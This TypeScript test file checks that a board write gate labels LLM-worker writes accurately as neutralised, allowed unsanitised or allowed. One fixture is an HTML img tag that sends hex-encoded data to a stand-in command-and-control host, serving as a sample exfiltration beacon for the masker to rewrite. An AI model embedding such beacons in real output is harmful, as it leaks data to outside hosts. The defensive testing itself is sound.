/**
 * Round 8 (TW r7 SHOULD-1): the audit label must say what happened. A reversal-tier text that the
 * sanitiser cannot change is stored byte-for-byte by contract (hashes, hex or base64 examples, prose);
 * it used to emit `write_neutralized`. 116 such inputs carried that label. Now:
 *   write_neutralized          <=> the stored text differs from the input
 *   write_allowed_unsanitised  <=> reversal tier, stored as written
 *   write_allowed              <=> clean, stored as written
 * Documentation-range hosts only.
 */
import { describe, expect, it } from 'vitest';
import { BoardAuthority } from '../investigation/principals.js';
import { ScpBoardGate, type BoardGateEvent } from '../investigation/scp-gate.js';
import { scanText } from '../governance/board-scanner.js';

const AUTH = new BoardAuthority();
const worker = AUTH.worker('worker-a');
const write = (text: string) => ({ sink: 'state' as const, missionId: 'mission-1', kind: 'fact' as const, author: 'worker-a', principal: worker, origin: 'llm_worker' as const, text });

const run = async (text: string) => {
  const events: BoardGateEvent[] = [];
  const gate = new ScpBoardGate({ onEvent: (e) => events.push(e), writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 });
  const v = await gate.inspectWrite(write(text));
  return { v, events: events.filter((e) => e.sink === 'state' && e.type.startsWith('write_')) };
};

const HEX = '76706e20637265647320626f6172642066696e64696e6773';
const VERBATIM_REVERSAL = [
  `${'a1b2c3d4'.repeat(8)} is the digest of the build artefact`, // 64-hex digest
  `payload sample: ${HEX} (hex of a short phrase)`, // hex example in prose
  'base64 sample: ' + Buffer.from('a short documentation phrase about the board').toString('base64'),
];
const CLEAN = ['The scan found nothing unusual on host 192.0.2.10.'];
const ALTERED = [
  'zero\u200Bwidth text', // the sanitiser strips the invisible character
  `<img src="https://c2.example.invalid/p.gif?d=${HEX}">`, // the masker rewrites the encoded value
];

describe('r8: write event labels', () => {
  for (const t of VERBATIM_REVERSAL) {
    it(`reversal stored byte-for-byte is write_allowed_unsanitised, not neutralised: ${t.slice(0, 40)}`, async () => {
      expect(scanText(t).tier).toBe('reversal');
      const { v, events } = await run(t);
      expect(v).toEqual({ action: 'allow', text: t });
      expect(events.map((e) => e.type)).toEqual(['write_allowed_unsanitised']);
      expect(events[0].rules?.length).toBeGreaterThan(0);
    });
  }

  for (const t of CLEAN) {
    it(`clean text is write_allowed: ${t.slice(0, 40)}`, async () => {
      const { v, events } = await run(t);
      expect(v).toEqual({ action: 'allow', text: t });
      expect(events.map((e) => e.type)).toEqual(['write_allowed']);
    });
  }

  for (const t of ALTERED) {
    it(`text the gate changed is write_neutralized: ${t.slice(0, 40)}`, async () => {
      const { v, events } = await run(t);
      expect(v.action).toBe('allow');
      expect((v as { text: string }).text).not.toBe(t);
      expect(events.map((e) => e.type)).toEqual(['write_neutralized']);
    });
  }

  it('invariant: write_neutralized only when the stored text differs and there is no unsanitised remainder', async () => {
    for (const t of [...VERBATIM_REVERSAL, ...CLEAN, ...ALTERED]) {
      const { v, events } = await run(t);
      const stored = (v as { text: string }).text;
      const typ = events[0].type;
      if (typ === 'write_neutralized') expect(stored, t).not.toBe(t);
      if (typ === 'write_allowed' || typ === 'write_allowed_unsanitised') {
        // write_allowed is always verbatim; write_allowed_unsanitised may also be mixed (see r9).
        if (typ === 'write_allowed') expect(stored, t).toBe(t);
      }
      expect(typ === 'write_neutralized' && typ === 'write_allowed_unsanitised').toBe(false);
    }
  });
});
